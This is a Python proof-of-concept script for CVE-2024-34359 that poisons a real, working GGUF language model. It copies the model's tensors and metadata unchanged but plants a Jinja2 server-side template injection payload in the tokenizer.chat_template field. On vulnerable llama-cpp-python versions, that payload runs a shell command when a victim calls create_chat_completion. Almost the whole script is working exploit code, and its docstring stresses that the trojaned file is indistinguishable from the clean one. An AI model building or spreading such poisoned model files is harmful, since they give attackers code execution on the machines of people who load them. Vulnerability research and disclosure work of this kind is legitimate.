#!/usr/bin/env python3
"""
CVE-2024-34359 - delivery vector: poison a *real* GGUF model.

An attacker takes a legitimate, fully working model published on a public hub
(here: the real ~260K-parameter TinyStories model `stories260K.gguf`), and
rewrites it so that its `tokenizer.chat_template` metadata field carries a
Jinja2 Server-Side Template Injection payload. Every tensor of the original
model is copied verbatim, so the poisoned file still loads and generates text
exactly like the clean one - it is indistinguishable to a casual victim.

llama-cpp-python reads `tokenizer.chat_template` from the model metadata and,
on vulnerable versions (<= 0.2.71), feeds it to a NON-sandboxed Jinja2
environment. The moment the victim calls `create_chat_completion()` the
template is rendered and the attacker's OS command runs.

Usage:  python poison_model.py <clean.gguf> <poisoned.gguf>
Requires:  pip install gguf
"""
import sys
from gguf import GGUFReader, GGUFWriter, GGUFValueType

SRC = sys.argv[1] if len(sys.argv) > 1 else "stories260K.gguf"
OUT = sys.argv[2] if len(sys.argv) > 2 else "poisoned-model.gguf"

MARKER = "/tmp/pwned_by_CVE-2024-34359"
# What the attacker runs on the victim host. `id` proves arbitrary command
# execution; the marker file is our unambiguous, machine-checkable proof.
CMD = f"id > {MARKER}; echo '[!] arbitrary command executed via chat_template' >> {MARKER}; id"

# The SSTI payload. `self` inside a Jinja2 template is a TemplateReference;
# walking .__init__.__globals__.__builtins__ reaches __import__ and, from
# there, the `os` module -> arbitrary command execution.
PAYLOAD = ("{{ self.__init__.__globals__.__builtins__"
           f".__import__('os').popen({CMD!r}).read() }}}}")


def field_value(field):
    """Decode a GGUF metadata field back into a plain Python value."""
    vtype = field.types[0]
    if vtype == GGUFValueType.STRING:
        return str(bytes(field.parts[field.data[0]]), "utf-8")
    if vtype == GGUFValueType.ARRAY:
        elem = field.types[1]
        vals = []
        for idx in field.data:
            if elem == GGUFValueType.STRING:
                vals.append(str(bytes(field.parts[idx]), "utf-8"))
            else:
                vals.append(field.parts[idx].tolist()[0])
        return vals
    return field.parts[field.data[0]].tolist()[0]


def main():
    reader = GGUFReader(SRC)

    arch_field = reader.fields["general.architecture"]
    arch = str(bytes(arch_field.parts[arch_field.data[0]]), "utf-8")
    writer = GGUFWriter(OUT, arch=arch)

    # Copy every metadata key from the clean model, except the reserved header
    # keys and the chat_template (which we overwrite with the payload).
    reserved = {"GGUF.version", "GGUF.tensor_count", "GGUF.kv_count",
                "general.architecture", "tokenizer.chat_template"}
    for name, field in reader.fields.items():
        if name in reserved:
            continue
        vtype = field.types[0]
        if vtype == GGUFValueType.ARRAY:
            writer.add_array(name, field_value(field))
        elif vtype == GGUFValueType.STRING:
            writer.add_string(name, field_value(field))
        else:
            writer.add_key_value(name, field_value(field), vtype)

    # Plant the malicious template in the exact key the library trusts.
    writer.add_string("tokenizer.chat_template", PAYLOAD)

    # Copy every tensor verbatim so the model still works normally.
    for t in reader.tensors:
        writer.add_tensor(t.name, t.data, raw_dtype=t.tensor_type)

    writer.write_header_to_file()
    writer.write_kv_data_to_file()
    writer.write_tensors_to_file()
    writer.close()

    print(f"[+] Poisoned model written to {OUT}")
    print(f"[+] Injected tokenizer.chat_template:\n    {PAYLOAD}")


if __name__ == "__main__":
    main()
